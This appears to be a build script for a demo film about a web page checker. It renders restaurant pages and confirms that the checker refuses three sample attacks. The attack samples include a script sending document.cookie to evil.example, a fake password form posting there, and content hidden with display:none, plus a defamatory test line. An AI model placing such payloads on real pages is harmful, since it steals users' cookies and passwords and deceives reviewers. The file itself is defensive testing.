// The restaurant pages in the film. They go through the real check and renderer (`pnpm build` first), and so do the three
// attacks: the film shows the answers they really get. Every page has its own folder in pages/. Writes pages.js and
// pages.css (the fonts), which the film loads.
import { readFileSync, writeFileSync } from "node:fs";
import { CLAIM, NAMES, SITE, check, face, read } from "./spec.mjs";

const RUDE = "<strong>The sushi next door is poison.</strong>";
const pages = Object.fromEntries(NAMES.map((name) => [name, read(name)]));
if (pages.rosa.html.split(CLAIM).length !== 2) throw new Error(`Da Rosa has to say ${CLAIM} once.`);

const out = {};
for (const [name, page] of Object.entries({ ...pages, rude: { ...pages.rosa, html: pages.rosa.html.replace(CLAIM, RUDE) } })) {
  const result = await check(page);
  if (result.errors.length) throw new Error(`${name}: ${JSON.stringify(result.errors.slice(0, 5), null, 1)}`);
  if (result.warnings.length) console.log(name, result.warnings.map((w) => `${w.code}: ${w.message}`));
  out[name] = { css: result.css, body: result.bodyHtml, alt: page.alt, fonts: page.fonts };
}
writeFileSync(new URL("pages.css", import.meta.url), `/* Made by pages.mjs. Do not edit. */\n${[...new Set(Object.values(pages).flatMap((p) => p.fonts.map((f) => face(f, "../fonts/"))))].sort().join("\n")}\n`);

const attacks = [
  { html: `<h1>Lucky Lounge</h1>\n<p>Cocktails until four</p>\n<script>\n  fetch("https://evil.example?" + document.cookie)\n</script>`, css: "" },
  { html: `<h1>Lucky Lounge</h1>\n<form action="https://evil.example">\n  <input type="password">\n  <button>Log in to see prices</button>\n</form>`, css: "" },
  { html: `<h1>Lucky Lounge</h1>\n<div class="nothing-here">\n  <ap-slot name="report"></ap-slot>\n</div>`, css: `.nothing-here {\n  display: none;\n}` },
];
for (const a of attacks) {
  const [problem] = (await check(a, 0)).errors;
  if (!problem) throw new Error(`this attack passes: ${a.html}`);
  a.problem = { code: problem.code, line: problem.line, column: problem.column, message: problem.message };
  console.log(a.problem);
}
// What the agent sends after hearing why the last one was refused.
const fixed = { html: attacks[2].html, css: `.nothing-here {\n  padding: 2rem;\n}` };
const again = await check(fixed, 0);
if (again.errors.length) throw new Error("the fixed page is refused");

writeFileSync(
  new URL("pages.js", import.meta.url),
  `// Made by pages.mjs. Do not edit.\nexport const SITE = ${JSON.stringify(SITE)};\nexport const PAGES = ${JSON.stringify(out, null, 1)};\nexport const SOURCE = ${JSON.stringify({ html: pages.rosa.html, css: pages.rosa.css }, null, 1)};\nexport const ATTACKS = ${JSON.stringify(attacks, null, 1)};\nexport const FIXED = ${JSON.stringify(fixed, null, 1)};\nexport const CODE = ${JSON.stringify(Object.values(pages).slice(1).map((p) => p.css.replace(/([{;}])/g, "$1\n").split("\n").filter(Boolean)), null, 0)};\n`,
);
